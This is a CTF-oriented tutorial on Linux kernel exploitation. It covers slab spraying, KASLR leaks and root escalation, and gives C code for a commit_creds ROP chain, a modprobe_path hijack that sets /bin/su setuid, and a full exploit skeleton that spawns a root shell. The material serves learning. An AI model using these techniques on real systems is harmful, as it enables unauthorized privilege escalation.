# Kernel Pwn

## Preparing the Environment

Typical kernel challenge package:

```text
kernel/
├── bzImage          # compressed kernel image
├── vmlinux          # uncompressed kernel (with symbols, for gdb)
├── initramfs.cpio.gz / rootfs.img
├── vuln.ko          # vulnerable driver
├── run.sh           # qemu launch script
└── (.config)        # build config, optional
```

### Unpack initramfs and edit the init script

```bash
mkdir initramfs && cd initramfs
zcat ../initramfs.cpio.gz | cpio -idm
# Or newc format:
# cpio -idm < ../initramfs.cpio

# Change init to get root (for CTF learning; real challenges usually setuid 1000)
sed -i 's|setuidgid 1000|setuidgid 0|g' init
# Or comment out the user-switching line

# Repack
find . | cpio -o --format=newc | gzip > ../initramfs.cpio.gz
cd ..
```

### Extract vmlinux (if only bzImage is given)

```bash
# Use the extract-vmlinux script (kernel source scripts/)
/usr/src/linux/scripts/extract-vmlinux ./bzImage > vmlinux
```

### QEMU launch parameter template

```bash
#!/bin/sh
qemu-system-x86_64 \
    -m 256M \
    -kernel ./bzImage \
    -initrd ./initramfs.cpio.gz \
    -cpu kvm64,+smep,+smap \
    -append "console=ttyS0 nokaslr quiet oops=panic panic=1" \
    -monitor /dev/null \
    -nographic \
    -no-reboot \
    -s    # open gdb port 1234
```

Protections corresponding to key parameters:

| Parameter | Meaning | Impact on exploitation |
|------|------|---------|
| `+smep` | Kernel mode cannot execute user-mode code | Must use ROP; cannot jump to user-mode shellcode |
| `+smap` | Kernel mode cannot access user-mode data | The rop chain cannot live in user mode; it must be in kernel mode (heap spray / msgsnd) |
| `+pku` | Protection Keys | Similar to SMAP |
| `nokaslr` | Disable KASLR | Function addresses are fixed |
| `kaslr` | Enable KASLR | Must leak |
| `pti=on` | KPTI (Meltdown fix) | Returning to user mode requires swapgs_restore_regs_and_return_to_usermode |

### Debugging

```bash
# Terminal 1
./run.sh   # with -s

# Terminal 2
gdb vmlinux
(gdb) target remote :1234
(gdb) b vulnerable_ioctl
(gdb) c
```

For GEF, prefer the bata24-maintained fork, which has dedicated pretty-printers for kernel structs.

## Vulnerability Type Triage

| Vulnerability | Typical source | Exploitation baseline |
|------|---------|---------|
| Kernel stack overflow | copy_from_user with controllable length | Stack canary + KASLR → ROP |
| Kernel heap overflow | kmalloc slab out-of-bounds write | slab spraying + overwrite an adjacent object |
| UAF | refcount bug / double free | Re-allocate the same slab → control the freed object |
| Integer overflow | size computation overflows → small allocation, large copy | Actually an overflow, same as above |
| TOCTOU | User-mode pointer dereferenced twice | userfaultfd / FUSE to stall time |
| race | Two threads calling ioctl simultaneously | Win the timing window |
| Arbitrary read/write | Already the ultimate primitive | Directly modify cred / modprobe_path |

## slab Spraying (core of heap pwn)

Spray kernel objects of a controllable size into the vulnerable slab to overwrite the target object.

| slab size | Spray object | Advantage |
|-----------|---------|------|
| kmalloc-64 / 96 | `seq_operations` | Has function pointers; overwriting it controls IP |
| kmalloc-1024 | `tty_struct` | Has ops pointers, elegant structure |
| kmalloc-4096 | `pipe_buffer` | The modern workhorse, still valid on 6.x |
| Any size | `msg_msg` | Controllable size (8 - 4096+), sysv msgsnd controls data |
| kmalloc-128 | `user_key_payload` | keyctl family of interfaces |

### msg_msg spray example

```c
// Triggered from user mode
int msqid = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);

struct {
    long mtype;
    char mtext[0x80 - 0x30];  // plus the 0x30 msg_msg header = kmalloc-128
} msg = { .mtype = 0x1337 };
memset(msg.mtext, 'A', sizeof(msg.mtext));

msgsnd(msqid, &msg, sizeof(msg.mtext), 0);   // spray into kmalloc-128
// ... trigger the vulnerability to overwrite
msgrcv(msqid, &msg, sizeof(msg.mtext), 0, 0); // read back to see if modified → leak
```

## Privilege Escalation Paths

### 1. commit_creds(prepare_kernel_cred(0)) ROP

Classic and universal. Prerequisite: control RIP (stack overflow / vtable hijack).

```c
// User-mode ROP chain
uint64_t rop[] = {
    pop_rdi,                          // pop rdi; ret
    0,                                // arg: 0
    prepare_kernel_cred,              // → returns root cred in rax
    pop_rdi,                          // pop rdi; ret
    /* placeholder, overwritten by the mov below */ 0,
    /* mov rdi, rax; ... ; ret */ 0,  // rax→rdi (some need a dedicated gadget)
    commit_creds,                     // set the current process cred = root
    swapgs_restore_regs_and_return_to_usermode + 22,  // skip the push sequence
    0, 0,                             // rax, rdi placeholders
    user_rip,                         // user-mode return function (cs/ss saved)
    user_cs, user_rflags, user_rsp, user_ss,
};
```

**Key gadgets** (find them in vmlinux with ROPgadget):

```bash
ROPgadget --binary vmlinux --only "pop|ret" | grep 'pop rdi'
ROPgadget --binary vmlinux --only "mov|ret" | grep 'mov rdi, rax'
```

Save cs/ss/rflags/rsp before returning to user mode:

```c
void save_state() {
    __asm__(
        "movq %%cs, %0\n"
        "movq %%ss, %1\n"
        "pushfq; popq %2\n"
        "movq %%rsp, %3\n"
        : "=r"(user_cs), "=r"(user_ss), "=r"(user_rflags), "=r"(user_rsp));
}
void shell() { system("/bin/sh"); }
```

### 2. modprobe_path → /tmp/x (least effort)

```text
Principle:
  - The kernel global modprobe_path defaults to "/sbin/modprobe"
  - When execve encounters a file with unknown magic, the kernel invokes modprobe_path as root
  - Change it to "/tmp/x", write /tmp/x (chmod +x), and trigger the unknown-magic execution
  
Applies when: you have an arbitrary write primitive but may not be able to ROP
```

```c
// 1. Prepare the payload
system("echo -e '#!/bin/sh\nchmod +s /bin/su' > /tmp/x");
system("chmod +x /tmp/x");

// 2. Prepare the trigger file
system("echo -e '\\xff\\xff\\xff\\xff' > /tmp/trigger");
system("chmod +x /tmp/trigger");

// 3. Vulnerability write: change modprobe_path to "/tmp/x\x00"
arbitrary_write(modprobe_path_addr, "/tmp/x\x00");

// 4. Trigger
system("/tmp/trigger");
// The kernel runs /tmp/x as root, which does chmod +s /bin/su

// 5. Use the setuid binary
system("/bin/su");
```

**modprobe_path address source**: the symbol in vmlinux, or /proc/kallsyms (if kptr_restrict=0).

### 3. core_pattern hijack

```text
Similar idea: /proc/sys/kernel/core_pattern controls the coredump handler
Change it to "|/tmp/x %P" so it is invoked when a process crashes
Downside: requires triggering a coredump, clunkier than modprobe_path
```

### 4. Disable SMEP/SMAP with kernel ROP

If you just want to jump back to user-mode shellcode (for learning), you can ROP to clear the cr4 bits:

```c
// CR4: SMEP = bit 20, SMAP = bit 21
// After disabling SMEP+SMAP, jmp to user-mode shellcode can run
uint64_t rop[] = {
    pop_rdi,
    0x6f0,                  // desired CR4 value (SMEP/SMAP bits cleared)
    mov_cr4_rdi,            // something like "mov cr4, rdi; pop rbp; ret"
    0,
    user_shellcode_addr,    // jump there (this step fails if SMEP is not yet off)
};
```

In practice **real exploits basically do not take this path** — a direct commit_creds ROP is shorter and more reliable.

## KASLR Leak Channels

| Source | Restriction | Notes |
|------|------|------|
| /proc/kallsyms | Real addresses only when `kptr_restrict=0` | Often open in CTF |
| /sys/module/.../sections/.text | Same as above | Module base |
| dmesg | Readable only when `dmesg_restrict=0` | oops messages leak addresses |
| Uninitialized kernel stack read | The vulnerability itself must allow arbitrary read | Residual addresses |
| msg_msg + vulnerability leak | OOB read after spraying | Universal |
| Side channels (Meltdown/Spectre) | KPTI fixed Meltdown | Not universal |
| SIDT/SGDT user-mode instructions | Old kernels may leak | Basically closed on modern kernels |

```c
// Classic: read from /proc/kallsyms
FILE *f = fopen("/proc/kallsyms", "r");
char line[256];
unsigned long commit_creds = 0;
while (fgets(line, sizeof(line), f)) {
    if (strstr(line, " commit_creds")) {
        commit_creds = strtoul(line, NULL, 16);
        break;
    }
}
unsigned long kbase = commit_creds - 0xXXXXX;  // offset from vmlinux
```

## Complete exploit template (user mode + ioctl trigger + ROP escalation + shell)

```c
// exploit.c — generic kernel pwn skeleton
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>

static unsigned long user_cs, user_ss, user_rflags, user_rsp;

static void save_state(void) {
    __asm__ volatile(
        "movq %%cs,   %0\n"
        "movq %%ss,   %1\n"
        "pushfq; popq %2\n"
        "movq %%rsp,  %3\n"
        : "=r"(user_cs), "=r"(user_ss), "=r"(user_rflags), "=r"(user_rsp)
        :: "memory");
}

static void win(void) {
    if (getuid() == 0) {
        puts("[+] root!");
        system("/bin/sh");
    } else {
        puts("[-] not root");
    }
    exit(0);
}

// === KASLR base (leak first, or hardcode when nokaslr) ===
#define KBASE_DEFAULT  0xffffffff81000000UL
#define OFF_COMMIT_CREDS         0x0xxxxx
#define OFF_PREPARE_KERNEL_CRED  0x0xxxxx
#define OFF_POP_RDI              0x0xxxxx
#define OFF_MOV_RDI_RAX          0x0xxxxx
#define OFF_SWAPGS_RESTORE       0x0xxxxx

int main(void) {
    save_state();

    // 1. leak the KASLR base (assumes /proc/kallsyms is readable here, or write your own leak primitive)
    unsigned long kbase = leak_kbase();

    unsigned long prepare_kernel_cred = kbase + OFF_PREPARE_KERNEL_CRED;
    unsigned long commit_creds        = kbase + OFF_COMMIT_CREDS;
    unsigned long pop_rdi             = kbase + OFF_POP_RDI;
    unsigned long mov_rdi_rax         = kbase + OFF_MOV_RDI_RAX;
    unsigned long swapgs_restore      = kbase + OFF_SWAPGS_RESTORE + 22;

    // 2. Build the ROP (on the user stack or on a sprayed fake stack)
    unsigned long *rop = mmap((void*)0x100000, 0x1000,
                              PROT_READ|PROT_WRITE,
                              MAP_PRIVATE|MAP_ANON|MAP_FIXED, -1, 0);
    int i = 0;
    rop[i++] = pop_rdi;
    rop[i++] = 0;
    rop[i++] = prepare_kernel_cred;
    rop[i++] = mov_rdi_rax;
    rop[i++] = commit_creds;
    rop[i++] = swapgs_restore;
    rop[i++] = 0;  // rax
    rop[i++] = 0;  // rdi
    rop[i++] = (unsigned long)win;
    rop[i++] = user_cs;
    rop[i++] = user_rflags;
    rop[i++] = (unsigned long)(rop + 100);  // temporary user rsp; may point high in the mmap
    rop[i++] = user_ss;

    // 3. Trigger the vulnerability so kernel RIP jumps to rop[0]
    int fd = open("/dev/vuln", O_RDWR);
    trigger(fd, rop);   // challenge-specific: ioctl / write / read

    return 0;
}
```

## Learning Reference: CVE-2022-0185

```text
Vulnerability: signed/unsigned confusion in the length computation of legacy_parse_param in fs/fs_context.c
      → kmalloc heap buffer overflow, arbitrary size, arbitrary data

Why it is a good learning sample:
1. Triggerable without root (unprivileged user namespace)
2. Overflow size fully controllable
3. Complete public writeup + PoC
4. Combines: user_ns exploitation, msg_msg spraying, UAF re-occupation, cross-cache exploitation

Learning path:
1. Build a kernel with CONFIG_USER_NS=y
2. Run Crusaders of Rust's original PoC: https://www.openwall.com/lists/oss-security/2022/01/18/7
3. Read willsroot.io's official writeup (the version hosted by PortSwigger)
4. Rewrite it manually: change the msg_msg spray to a pipe_buffer spray (practice a different slab path)
5. Add a KASLR leak (the original uses /proc/kallsyms; after a hardened version disables it, switch to OOB read)
```

Mapping of main technical points to sections of this document:

- Vulnerability type → "Kernel heap overflow"
- Spray object → "msg_msg spray"
- Escalation method → "commit_creds ROP" or "modprobe_path"
- KASLR leak → "/proc/kallsyms" or "msg_msg + vulnerability leak"

## Caveats

- **CONFIG_RANDOM_KSTACK_OFFSET / RANDOMIZE_KSTACK_OFFSET_DEFAULT** randomizes the kernel stack base by 0-1023 on every syscall, affecting every exploit that depends on a fixed stack offset
- **CONFIG_SLAB_FREELIST_RANDOM / HARDENED** randomizes object allocation within a slab, lowering spray success; spray more
- **CONFIG_STATIC_USERMODEHELPER** makes modprobe_path the read-only `static_usermodehelper_path`, defeating modprobe attacks
- **KPTI** separates user/kernel page tables, so returning to user mode must go through the `swapgs_restore_regs_and_return_to_usermode` trampoline; you cannot just swapgs+iretq
- **FG-KASLR** (function-granular KASLR) randomizes at function granularity, requiring leaks of multiple symbols to derive each function's offset
- **CET / IBT** (Intel control-flow enforcement) requires indirect jumps to land on ENDBR instructions, invalidating some gadgets
- **Do not call printk for test output inside the kernel** — serial IO changes timing and breaks races; debug with a magic register value (rcx=0xdeadbeef) + a gdb watchpoint
